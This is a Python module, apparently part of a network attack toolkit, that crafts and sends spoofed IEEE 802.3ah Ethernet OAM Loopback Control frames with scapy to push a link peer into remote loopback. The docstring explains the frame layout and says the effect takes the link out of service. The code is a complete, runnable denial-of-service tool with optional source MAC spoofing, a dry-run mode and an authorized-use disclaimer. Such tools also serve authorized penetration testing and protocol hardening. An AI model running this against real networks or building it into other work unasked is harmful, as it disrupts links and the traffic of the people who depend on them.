"""Ethernet OAM spoofing: send Loopback Control OAMPDUs (IEEE 802.3ah) to a neighbour you do not own.

Ethernet OAM (clause 57) runs between the two ends of a point-to-point link, in OAMPDUs sent to the
Slow_Protocols_Multicast address 01:80:c2:00:00:02 with EtherType 0x8809 and subtype 0x03. A
Loopback Control OAMPDU (code 0x04) asks the peer to enable or disable remote loopback, in which the
peer returns the traffic it receives instead of processing it. A peer that accepts the command from
any station on the link can be put into loopback, which takes the link out of service for its
traffic.

This module sends the command from the operator's port. It does not check that the peer is in an OAM
mode that honours loopback, and it sends no other OAMPDU. The effect is observed on the peer or the
switch: whether the port enters loopback, and whether the link carries traffic afterwards.

Frame layout (IEEE 802.3, clause 57): Ethernet II to 01:80:c2:00:00:02, EtherType 0x8809, then the
OAMPDU: subtype 0x03, flags (2 octets), code 0x04, one command octet (0x01 enable, 0x02 disable),
padded to the 46-octet minimum Ethernet payload.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

OAM_DEST_MAC = "01:80:c2:00:00:02"
ETHERTYPE_SLOW_PROTOCOLS = 0x8809
SUBTYPE_OAM = 0x03
CODE_LOOPBACK_CONTROL = 0x04
LOOPBACK_ENABLE = 0x01
LOOPBACK_DISABLE = 0x02
MIN_PAYLOAD = 46
MAX_FLAGS = 0xFFFF
DEFAULT_FLAGS = 0x0010  # local stable; a default an operator can change, not verified against a device
MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0

COMMANDS = {"enable": LOOPBACK_ENABLE, "disable": LOOPBACK_DISABLE}


@dataclass(frozen=True)
class OamLoopbackConfig:
    iface: str                        # operator interface, on the link under test
    command: str = "enable"           # "enable" or "disable" remote loopback on the peer
    flags: int = DEFAULT_FLAGS        # OAMPDU flags field, 0 to 0xFFFF
    source_mac: str = ""              # Ethernet source; empty = this interface's MAC
    count: int = 3                    # OAMPDUs to send
    interval: float = 1.0             # seconds between OAMPDUs
    dry_run: bool = False             # build OAMPDUs but do not send them

    def __post_init__(self) -> None:
        if self.command not in COMMANDS:
            raise ValueError("The command must be 'enable' or 'disable'.")
        if not 0 <= self.flags <= MAX_FLAGS:
            raise ValueError("The flags must be between 0 and 0xFFFF.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class OamLoopbackStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_loopback_payload(flags: int, command: str) -> bytes:
    """OAMPDU body after the Ethernet header: subtype, flags, code, command, padded to the minimum payload."""
    body = bytes([SUBTYPE_OAM]) + struct.pack(">H", flags) + bytes([CODE_LOOPBACK_CONTROL, COMMANDS[command]])
    return body + bytes(MIN_PAYLOAD - len(body))


def build_loopback_frame(source_mac: str, flags: int, command: str) -> Packet:
    """Ethernet II frame carrying a Loopback Control OAMPDU from `source_mac`."""
    return (
        Ether(src=normalize_unicast_mac(source_mac), dst=OAM_DEST_MAC, type=ETHERTYPE_SLOW_PROTOCOLS)
        / Raw(load=build_loopback_payload(flags, command))
    )


def run_ethernet_oam_loopback(
    config: OamLoopbackConfig,
    stop_event: threading.Event,
    on_progress: Callable[[OamLoopbackStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> OamLoopbackStats:
    """Send `count` Loopback Control OAMPDUs with the configured command, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)

    if config.dry_run:
        stats = OamLoopbackStats(
            source_mac=mac,
            status=f"Dry run: would send {config.count} Loopback Control OAMPDU(s) to {config.command}. Nothing sent.",
        )
        on_progress(replace(stats))
        return stats

    stats = OamLoopbackStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(build_loopback_frame(mac, config.flags, config.command), iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} Loopback Control OAMPDU(s) to {config.command} remote loopback. "
        "Check on the peer whether its port entered loopback and whether the link still carries traffic."
    )
    on_progress(replace(stats))
    return stats
